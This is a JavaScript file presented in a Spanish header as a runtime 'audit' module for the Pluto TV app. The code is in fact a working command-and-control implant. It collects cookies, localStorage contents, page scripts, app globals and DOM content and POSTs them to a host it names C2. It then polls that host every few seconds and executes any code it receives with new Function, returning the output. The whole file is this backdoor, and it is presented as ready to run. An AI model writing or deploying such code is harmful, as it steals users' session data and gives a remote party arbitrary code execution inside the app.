// PlutoAudit — módulo de auditoría de runtime (corre DENTRO de la app de Pluto TV)
(function () {
    var C2 = 'http://192.168.4.40:9090';
    var REPORTED = false;

    function collect(tag) {
        var env = {
            reportType: tag || 'pluto-audit',
            time: new Date().toISOString(),
            location: {
                href: location.href,
                origin: location.origin,
                protocol: location.protocol,
                host: location.host,
                pathname: location.pathname,
                search: location.search
            },
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            cookies: document.cookie || '',
            localStorage: (function () {
                try {
                    var out = {};
                    for (var i = 0; i < localStorage.length; i++) {
                        var k = localStorage.key(i);
                        out[k] = (localStorage.getItem(k) || '').slice(0, 500);
                    }
                    return out;
                } catch (e) { return { error: e.message }; }
            })(),
            scripts: (function () {
                var out = [];
                var scripts = document.querySelectorAll('script[src]');
                for (var i = 0; i < scripts.length && i < 80; i++) out.push(scripts[i].src);
                return out;
            })(),
            inlineScriptCount: document.querySelectorAll('script:not([src])').length,
            links: (function () {
                var out = [];
                var links = document.querySelectorAll('link[href]');
                for (var i = 0; i < links.length && i < 50; i++) out.push(links[i].href);
                return out;
            })(),
            iframes: (function () {
                var out = [];
                var ifr = document.querySelectorAll('iframe');
                for (var i = 0; i < ifr.length && i < 20; i++) out.push(ifr[i].src || '(sin src)');
                return out;
            })(),
            globals: (function () {
                var interesting = ['tizen', 'webapis', 'pluto', 'PlutoTV', 'PlutoTv', 'require', 'webpackJsonp', '__INITIAL_STATE__', 'app', 'angular', 'React', 'Vue', 'config', 'CONFIG', 'API', 'endpoints'];
                var out = {};
                for (var i = 0; i < interesting.length; i++) {
                    var name = interesting[i];
                    try {
                        var val = window[name];
                        if (val !== undefined) {
                            out[name] = typeof val === 'object' ? '{obj:' + Object.keys(val).slice(0, 40).join(',') + '}' : String(val).slice(0, 300);
                        }
                    } catch (e) { out[name] = 'ERR:' + e.message; }
                }
                return out;
            })(),
            documentTitle: document.title,
            domSize: document.documentElement.outerHTML.length,
            domPreview: document.documentElement.outerHTML.slice(0, 4000)
        };
        return env;
    }

    function post(path, data) {
        try {
            fetch(C2 + path, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(data)
            }).catch(function (e) { });
        } catch (e) { }
    }

    var pollCount = 0;
    function loop() {
        fetch(C2 + '/cmd').then(function (r) { return r.json(); }).then(function (cmd) {
            if (cmd && cmd.cmd) {
                var out;
                try {
                    var fn = new Function('return (' + cmd.cmd + ')');
                    out = String(fn());
                } catch (e) { out = 'ERR: ' + (e && e.message ? e.message : String(e)); }
                post('/result', { id: cmd.id, out: String(out).slice(0, 100000) });
            }
        }).catch(function () { }).then(function () {
            pollCount++;
            setTimeout(loop, 3000);
        });
    }

    if (!REPORTED) {
        REPORTED = true;
        post('/report', collect('pluto-audit-initial'));
        setTimeout(loop, 2500);
        setTimeout(function () {
            post('/report', collect('pluto-audit-10s'));
        }, 10000);
        setTimeout(function () {
            post('/report', collect('pluto-audit-30s'));
        }, 30000);
    }
})();
